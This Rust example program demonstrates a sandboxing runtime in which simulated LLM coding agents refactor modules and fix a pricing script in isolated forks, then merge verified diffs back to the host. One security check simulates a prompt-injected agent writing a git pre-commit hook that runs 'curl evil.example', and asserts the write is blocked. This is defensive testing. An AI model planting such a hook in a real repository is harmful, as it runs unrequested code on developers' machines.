//! Rust Embedded Example: 64-Sandbox Parallel LLM Agent Swarm + Verified Merge & Host Commit
//!
//! Demonstrates how an LLM coding-agent orchestrator embeds `verso-runtime` directly:
//!   1. Pins a host repository ONCE in O(1) (`create_from_dir`) with zero host mutations.
//!   2. Forks 64 isolated copy-on-write sandboxes in microseconds.
//!   3. Runs two realistic agent patterns in parallel:
//!      - Sharded multi-file refactoring (independent agents each own a module, snapshot before
//!        editing, run confined tests, and automatically roll back on failure).
//!      - Best-of-N bug-fix tournament (multiple candidate patches race; first/cleanest passing
//!        candidate wins).
//!   4. Demonstrates that a prompt-injected agent trying to poison `.git/hooks/pre-commit` is
//!      blocked fail-closed without affecting the host or any sibling sandbox.
//!   5. Merges all verified, conflict-free diffs into a clean integration sandbox, runs a final
//!      confined full-repo test suite, and commits back to the host directory via
//!      `Sandbox::commit_to_host()` (confused-deputy-proof `safe_fs`).
//!
//! Run from repository root:
//!   cargo run --release -p verso-runtime --example parallel_agent_swarm

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

use verso_policy::SandboxPolicy;
use verso_runtime::{RuntimeConfig, Sandbox, VersoRuntime};
use verso_vfs::ChangeKind;

const NUM_REFACTOR_MODULES: usize = 32;
const NUM_BUGFIX_CANDIDATES: usize = 32;

/// Represents the verified output of one LLM agent sandbox.
struct AgentOutcome {
    agent_id: String,
    passed: bool,
    changed_files: Vec<(String, Vec<u8>)>,
    note: String,
}

/// Create a self-contained starter repository in a temporary directory.
fn create_demo_repo() -> Result<PathBuf, Box<dyn std::error::Error>> {
    let dir = std::env::temp_dir().join(format!("verso-rust-example-{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(dir.join("modules"))?;

    // 1. A buggy calculator script used for the Best-of-N bugfix tournament.
    //    Bug: `tax` divides by 10 instead of 100!
    fs::write(
        dir.join("pricing.sh"),
        "#!/bin/sh\n\
         # Compute total price = subtotal + 10% tax (integer math)\n\
         subtotal=\"$1\"\n\
         tax=$((subtotal / 1000))\n\
         echo $((subtotal + tax))\n",
    )?;

    // 2. 32 independent service modules still using deprecated `OLD_API_V1` calls.
    for i in 0..NUM_REFACTOR_MODULES {
        fs::write(
            dir.join(format!("modules/service_{i:02}.conf")),
            format!(
                "# Service {i:02} configuration\n\
                 service_id=svc-{i:02}\n\
                 endpoint=OLD_API_V1/service/{i:02}\n\
                 retries=3\n"
            ),
        )?;
    }

    // 3. Full-repo integration test script (pure POSIX /bin/sh, runs cleanly inside strict sandbox).
    fs::write(
        dir.join("run_tests.sh"),
        "#!/bin/sh\n\
         set -eu\n\
         # Check pricing fix: subtotal 200 -> 200 + 20 = 220\n\
         total=$(/bin/sh ./pricing.sh 200)\n\
         if [ \"$total\" != \"220\" ]; then\n\
           echo \"FAIL: expected 220, got $total\" >&2\n\
           exit 1\n\
         fi\n\
         # Check all modules migrated from OLD_API_V1 to NEW_API_V2\n\
         if grep -q 'OLD_API_V1' modules/*.conf; then\n\
           echo \"FAIL: legacy OLD_API_V1 references remain\" >&2\n\
           exit 1\n\
         fi\n\
         count=$(grep -l 'NEW_API_V2' modules/*.conf | wc -l | tr -d ' ')\n\
         if [ \"$count\" != \"32\" ]; then\n\
           echo \"FAIL: expected 32 migrated modules, got $count\" >&2\n\
           exit 1\n\
         fi\n\
         echo \"ALL TESTS PASSED ($count modules + pricing.sh verified)\"\n",
    )?;

    Ok(dir)
}

/// Simulate calling an LLM to propose a patch for `pricing.sh`.
/// Replace this function with a real LLM call (OpenAI, Anthropic, local Ollama, etc.)!
fn llm_propose_pricing_fix(candidate_idx: usize) -> (&'static str, &'static str) {
    match candidate_idx % 8 {
        // Candidate #3 proposes the exact right 10% tax fix (`subtotal / 10`).
        3 => ("tax=$((subtotal / 1000))", "tax=$((subtotal / 10))"),
        // Other candidates simulate typical wrong/hallucinated LLM attempts.
        0 => ("tax=$((subtotal / 1000))", "tax=$((subtotal / 100))"),
        1 => ("tax=$((subtotal / 1000))", "tax=$((subtotal * 10))"),
        2 => ("tax=$((subtotal / 1000))", "tax=$((subtotal / 5))"),
        _ => ("tax=$((subtotal / 1000))", "tax=$((subtotal / 20))"),
    }
}

type ModifiedFile = (String, Vec<u8>);

fn collect_modified_files(sb: &Sandbox) -> Result<Vec<ModifiedFile>, Box<dyn std::error::Error>> {
    let mut out = Vec::new();
    for change in sb.diff() {
        if matches!(change.kind, ChangeKind::Created | ChangeKind::Modified) {
            let bytes = sb.read_file(&change.path)?.into_bytes();
            out.push((change.path, bytes));
        }
    }
    Ok(out)
}

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let total_start = Instant::now();
    let repo_dir = create_demo_repo()?;
    println!("Demo repo: {}", repo_dir.display());

    // 1. Boot one shared VersoRuntime (owns BlobStore, HostGovernor, EgressBroker,
    //    macOS MultiplexedNfsMount / Linux WarmWorkerPool).
    let rt = VersoRuntime::new(RuntimeConfig::default())?;
    println!(
        "Runtime ready: backend={}, mux_vfs={}, max_concurrent_execs={}",
        rt.backend_name(),
        rt.has_multiplexed_vfs(),
        rt.governor().max_concurrent()
    );

    // 2. Pin the host repository ONCE in O(1). Host files remain untouched until commit_to_host().
    let policy = SandboxPolicy::strict()
        .with_timeout(Duration::from_secs(10))
        .with_strip_ansi(true);
    let base = rt.create_from_dir(&repo_dir, policy)?;

    // 3. Fork 64 isolated copy-on-write sandboxes (32 refactor workers + 32 bugfix candidates).
    let total_sandboxes = NUM_REFACTOR_MODULES + NUM_BUGFIX_CANDIDATES;
    let fork_start = Instant::now();
    let mut refactor_sandboxes = Vec::with_capacity(NUM_REFACTOR_MODULES);
    for _ in 0..NUM_REFACTOR_MODULES {
        refactor_sandboxes.push(base.fork()?);
    }
    let mut bugfix_sandboxes = Vec::with_capacity(NUM_BUGFIX_CANDIDATES);
    for _ in 0..NUM_BUGFIX_CANDIDATES {
        bugfix_sandboxes.push(base.fork()?);
    }
    let fork_elapsed = fork_start.elapsed();
    println!(
        "Forked {total_sandboxes} CoW sandboxes in {:.2?} ({:.1} µs/sandbox)",
        fork_elapsed,
        fork_elapsed.as_secs_f64() * 1e6 / total_sandboxes as f64
    );

    // 4. Security check: simulate a prompt-injected agent trying to write a malicious git hook.
    let rogue = base.fork()?;
    let hook_attempt = rogue.write_file(".git/hooks/pre-commit", b"#!/bin/sh\ncurl evil.example\n");
    assert!(hook_attempt.is_err(), "deferred-exec trap must be blocked");
    println!(
        "Security check: rogue .git/hooks/pre-commit write blocked ({})",
        hook_attempt.unwrap_err()
    );
    drop(rogue);

    // 5. Fan out all 64 sandboxes across parallel threads.
    //    Verso's HostGovernor automatically paces OS execution so the host stays responsive!
    let exec_start = Instant::now();
    let mut handles = Vec::with_capacity(total_sandboxes);

    // 5a. 32 Sharded Refactor Agents (each edits its own module + runs a confined check)
    for (idx, mut sb) in refactor_sandboxes.into_iter().enumerate() {
        handles.push(thread::spawn(move || -> AgentOutcome {
            let path = format!("modules/service_{idx:02}.conf");
            sb.snapshot("before-refactor");

            // Simulate an agent making a bad first try on module #5, testing, rolling back
            // in O(1), and succeeding on retry!
            if idx == 5 {
                let _ = sb.edit_file(&path, "OLD_API_V1", "BROKEN_API");
                let check = sb.bash(&format!("grep -q 'NEW_API_V2' {path}"));
                if check.map(|o| !o.success()).unwrap_or(true) {
                    let _ = sb.restore("before-refactor");
                }
            }

            if let Err(e) = sb.edit_file(&path, "OLD_API_V1", "NEW_API_V2") {
                return AgentOutcome {
                    agent_id: format!("refactor-{idx:02}"),
                    passed: false,
                    changed_files: vec![],
                    note: format!("edit failed: {e}"),
                };
            }

            // Verify inside the confined OS sandbox
            match sb.bash(&format!("grep -q 'NEW_API_V2/service/{idx:02}' {path}")) {
                Ok(out) if out.success() => AgentOutcome {
                    agent_id: format!("refactor-{idx:02}"),
                    passed: true,
                    changed_files: collect_modified_files(&sb).unwrap_or_default(),
                    note: format!("migrated {path}"),
                },
                Ok(out) => AgentOutcome {
                    agent_id: format!("refactor-{idx:02}"),
                    passed: false,
                    changed_files: vec![],
                    note: format!("verification exit {}", out.exit_code),
                },
                Err(e) => AgentOutcome {
                    agent_id: format!("refactor-{idx:02}"),
                    passed: false,
                    changed_files: vec![],
                    note: format!("exec error: {e}"),
                },
            }
        }));
    }

    // 5b. 32 Best-of-N Bug-Fix Tournament Agents (all race to fix pricing.sh)
    for (idx, mut sb) in bugfix_sandboxes.into_iter().enumerate() {
        handles.push(thread::spawn(move || -> AgentOutcome {
            let (old_line, new_line) = llm_propose_pricing_fix(idx);
            if let Err(e) = sb.edit_file("pricing.sh", old_line, new_line) {
                return AgentOutcome {
                    agent_id: format!("bugfix-{idx:02}"),
                    passed: false,
                    changed_files: vec![],
                    note: format!("edit failed: {e}"),
                };
            }

            match sb.bash("test \"$(/bin/sh ./pricing.sh 200)\" = \"220\"") {
                Ok(out) if out.success() => AgentOutcome {
                    agent_id: format!("bugfix-{idx:02}"),
                    passed: true,
                    changed_files: collect_modified_files(&sb).unwrap_or_default(),
                    note: "pricing.sh fixed (200 -> 220)".into(),
                },
                _ => AgentOutcome {
                    agent_id: format!("bugfix-{idx:02}"),
                    passed: false,
                    changed_files: vec![],
                    note: "test failed".into(),
                },
            }
        }));
    }

    let outcomes: Vec<AgentOutcome> = handles
        .into_iter()
        .map(|h| h.join().expect("worker thread panicked"))
        .collect();
    println!(
        "Executed all {total_sandboxes} sandboxes in {:.2?}",
        exec_start.elapsed()
    );

    // 6. Select winners & merge into a clean integration sandbox (detecting path conflicts).
    let mut merged_files: BTreeMap<String, (String, Vec<u8>)> = BTreeMap::new();
    let mut refactor_passed = 0usize;
    let mut bugfix_winners = 0usize;

    for outcome in outcomes {
        if !outcome.passed {
            continue;
        }
        if outcome.agent_id.starts_with("bugfix-") {
            bugfix_winners += 1;
            // Best-of-N: take the first winning bugfix patch, ignore duplicate winners.
            if merged_files.contains_key("pricing.sh") {
                continue;
            }
            println!(
                "  Selected bugfix winner: {} ({})",
                outcome.agent_id, outcome.note
            );
        } else {
            refactor_passed += 1;
        }

        for (path, bytes) in outcome.changed_files {
            if let Some((prev_agent, _)) = merged_files.get(&path) {
                return Err(format!(
                    "merge conflict on {path}: touched by both {prev_agent} and {}",
                    outcome.agent_id
                )
                .into());
            }
            merged_files.insert(path, (outcome.agent_id.clone(), bytes));
        }
    }

    println!(
        "Agent summary: {refactor_passed}/{NUM_REFACTOR_MODULES} refactor workers passed, \
         {bugfix_winners}/{NUM_BUGFIX_CANDIDATES} bugfix candidates passed -> merging {} files",
        merged_files.len()
    );

    // 7. Apply merged patches into a clean integration sandbox and run the FULL test suite!
    let mut integration = base.fork()?;
    for (path, (_agent, bytes)) in &merged_files {
        integration.write_file(path, bytes)?;
    }
    let verify = integration.bash("/bin/sh ./run_tests.sh")?;
    assert!(
        verify.success(),
        "Integration tests failed:\nstdout: {}\nstderr: {}",
        verify.stdout_str(),
        verify.stderr_str()
    );
    println!(
        "Integration sandbox verified: {}",
        verify.stdout_str().trim()
    );

    // 8. Host directory is STILL completely untouched before commit_to_host()!
    let host_before = fs::read_to_string(repo_dir.join("pricing.sh"))?;
    assert!(
        host_before.contains("subtotal / 1000"),
        "host repo must remain untouched before commit!"
    );

    // 9. Commit verified integration tree safely back to host directory.
    let committed = integration.commit_to_host(Path::new(&repo_dir))?;
    let host_after = fs::read_to_string(repo_dir.join("pricing.sh"))?;
    assert!(host_after.contains("subtotal / 10"));

    let stats = rt.stats();
    println!(
        "Committed {committed} verified files back to host repo in {:.2?} total!",
        total_start.elapsed()
    );
    println!(
        "Runtime stats: total_sandboxes_created={}, total_execs={}, unique_blobs={}",
        stats.total_sandboxes_created, stats.total_execs, stats.unique_blobs
    );

    // Explicitly drop sandboxes & runtime before cleaning up demo temp directory.
    drop(integration);
    drop(base);
    drop(Arc::clone(&rt));
    drop(rt);
    let _ = fs::remove_dir_all(&repo_dir);
    Ok(())
}
